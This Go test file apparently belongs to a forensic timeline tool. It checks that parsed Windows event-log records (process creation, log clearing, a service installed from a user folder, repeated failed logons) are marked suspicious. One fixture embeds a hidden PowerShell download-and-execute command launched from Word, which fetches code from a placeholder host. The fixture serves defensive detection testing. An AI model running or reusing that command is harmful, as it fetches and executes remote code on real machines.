package eventlog

import (
	"testing"

	"github.com/maxb1906/scelle/internal/timeline"
)

const x4688 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><Level>0</Level><TimeCreated SystemTime="2026-11-26T08:00:00.1234567Z"/><EventRecordID>42</EventRecordID><Execution ProcessID="4"/><Channel>Security</Channel><Computer>PC</Computer><Security/></System><EventData><Data Name="SubjectUserName">bob</Data><Data Name="SubjectDomainName">PC</Data><Data Name="NewProcessId">0x1a2c</Data><Data Name="NewProcessName">C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Data><Data Name="CommandLine">powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://x')"</Data><Data Name="ParentProcessName">C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE</Data></EventData></Event>`

const x1102 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Eventlog"/><EventID>1102</EventID><Level>4</Level><TimeCreated SystemTime="2026-11-26T09:00:00Z"/><EventRecordID>43</EventRecordID><Channel>Security</Channel><Computer>PC</Computer></System><UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog"><SubjectUserSid>S-1-5-21-1</SubjectUserSid><SubjectUserName>bob</SubjectUserName><SubjectDomainName>PC</SubjectDomainName></LogFileCleared></UserData></Event>`

const x7045 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID Qualifiers="16384">7045</EventID><Level>4</Level><TimeCreated SystemTime="2026-11-26T10:00:00Z"/><EventRecordID>7</EventRecordID><Channel>System</Channel><Computer>PC</Computer></System><EventData><Data Name="ServiceName">evilsvc</Data><Data Name="ImagePath">C:\Users\Public\svc.exe</Data><Data Name="ServiceType">user mode service</Data><Data Name="StartType">auto start</Data><Data Name="AccountName">LocalSystem</Data></EventData></Event>`

const x4625 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4625</EventID><TimeCreated SystemTime="2026-11-26T10:00:00Z"/><Channel>Security</Channel></System><EventData><Data Name="TargetUserName">admin</Data><Data Name="IpAddress">203.0.113.9</Data><Data Name="LogonType">3</Data></EventData></Event>`

func TestParseAndTimeline(t *testing.T) {
	e, err := ParseXML(x4688)
	if err != nil {
		t.Fatal(err)
	}
	if e.EventID != 4688 || e.RecordID != 42 || e.Data["SubjectUserName"] != "bob" || e.Time.Nanosecond() != 123456700 {
		t.Fatalf("%+v", e)
	}
	ev := Timeline(e, "evenements/security.json")
	if ev.Marking != timeline.Suspicious || ev.PID != 0x1a2c || ev.User != `PC\bob` {
		t.Fatalf("%+v", ev)
	}
	e, _ = ParseXML(x1102)
	if e.Data["SubjectUserName"] != "bob" {
		t.Fatalf("userdata %+v", e.Data)
	}
	if ev := Timeline(e, ""); ev.Marking != timeline.Suspicious {
		t.Fatal("1102 not suspicious")
	}
	e, _ = ParseXML(x7045)
	if e.EventID != 7045 {
		t.Fatal("qualifiers broke EventID")
	}
	if ev := Timeline(e, ""); ev.Marking != timeline.Suspicious {
		t.Fatalf("7045 user dir: %+v", ev)
	}
	var fails []*Event
	for i := 0; i < 12; i++ {
		f, _ := ParseXML(x4625)
		fails = append(fails, f)
	}
	if bf := BruteForce(fails, 10); len(bf) != 1 || bf[0].Marking != timeline.Suspicious {
		t.Fatalf("%+v", bf)
	}
}
